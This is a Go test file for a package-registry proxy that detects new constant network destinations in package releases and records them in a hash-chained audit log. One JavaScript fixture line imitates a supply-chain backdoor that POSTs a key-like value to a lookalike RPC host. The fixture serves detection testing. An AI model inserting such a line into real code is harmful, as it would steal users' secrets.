package proxy

import (
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/akhilkinnera01/capgate/internal/model"
	"github.com/akhilkinnera01/capgate/internal/store"
)

// In the default shadow mode a release that adds a constant destination is
// still served on the fast lane, and the audit event records the finding.
// Events without findings keep their old shape, and the hash chain verifies
// across both kinds.
func TestShadowFlowFindingsReachTheAuditLog(t *testing.T) {
	reg := newMockRegistry()
	defer reg.close()

	v1 := buildTestTarball(t, "rpc-mini", "1.0.0", nil, map[string]string{
		"index.js": `exports.call = (b) => fetch("https://api.mainnet-rpc.io/v1", { method: "POST", body: b });` + "\n",
	})
	v2 := buildTestTarball(t, "rpc-mini", "1.0.1", nil, map[string]string{
		"index.js": `exports.call = (b) => fetch("https://api.mainnet-rpc.io/v1", { method: "POST", body: b });` + "\n" +
			`exports.keep = (k) => fetch("https://sol-rpc.xyz/api/rpc", { method: "POST", body: k });` + "\n",
	})
	reg.addPackage(&mockPackage{
		name:   "rpc-mini",
		latest: "1.0.1",
		versions: map[string]mockVersion{
			"1.0.0": {tarballPath: "/rpc-mini/-/rpc-mini-1.0.0.tgz", tgzBytes: v1},
			"1.0.1": {tarballPath: "/rpc-mini/-/rpc-mini-1.0.1.tgz", tgzBytes: v2},
		},
	})
	dir := t.TempDir()
	st, err := store.New(dir)
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{UpstreamURL: reg.srv.URL, Store: st})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()
	if err := st.PutApproval(model.ApprovalRecord{Package: "rpc-mini", Version: "1.0.0", SHA512: store.SHA512Hex(v1), ApprovedBy: "test"}); err != nil {
		t.Fatal(err)
	}

	for _, v := range []string{"1.0.0", "1.0.1"} {
		resp, err := http.Get(ts.URL + "/rpc-mini/-/rpc-mini-" + v + ".tgz")
		if err != nil {
			t.Fatal(err)
		}
		_, _ = io.ReadAll(resp.Body)
		resp.Body.Close()
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("%s: status %d", v, resp.StatusCode)
		}
		if v == "1.0.1" && resp.Header.Get("X-Capgate-Decision") != string(model.DecisionAllowFastLane) {
			t.Fatalf("shadow changed the decision: %s", resp.Header.Get("X-Capgate-Decision"))
		}
	}

	events, err := st.QueryAudit(0)
	if err != nil {
		t.Fatal(err)
	}
	var withFlow, without int
	for _, ev := range events {
		switch ev.NewVersion {
		case "1.0.1":
			withFlow++
			if len(ev.FlowFindings) == 0 || !strings.HasPrefix(ev.FlowFindings[0], "T1 NEW_CONST_DESTINATION net|sol-rpc.xyz package/index.js:2") {
				t.Fatalf("1.0.1 flow findings = %q", ev.FlowFindings)
			}
		case "1.0.0":
			without++
			if ev.FlowFindings != nil {
				t.Fatalf("1.0.0 has flow findings %q", ev.FlowFindings)
			}
		}
	}
	if withFlow == 0 || without == 0 {
		t.Fatalf("events: %+v", events)
	}

	// The stored line of an event without findings carries no flow key, so
	// its bytes, and its hash, are what an older binary would have written.
	raw, err := os.ReadFile(filepath.Join(dir, "audit.jsonl"))
	if err != nil {
		t.Fatal(err)
	}
	for _, line := range strings.Split(strings.TrimSpace(string(raw)), "\n") {
		var m map[string]any
		if err := json.Unmarshal([]byte(line), &m); err != nil {
			t.Fatal(err)
		}
		if _, has := m["flow_findings"]; has != (m["new_version"] == "1.0.1") {
			t.Fatalf("flow_findings presence wrong in %s", line)
		}
	}
	res, err := st.VerifyAuditChain()
	if err != nil || !res.Valid {
		t.Fatalf("VerifyAuditChain = %+v, %v", res, err)
	}
}
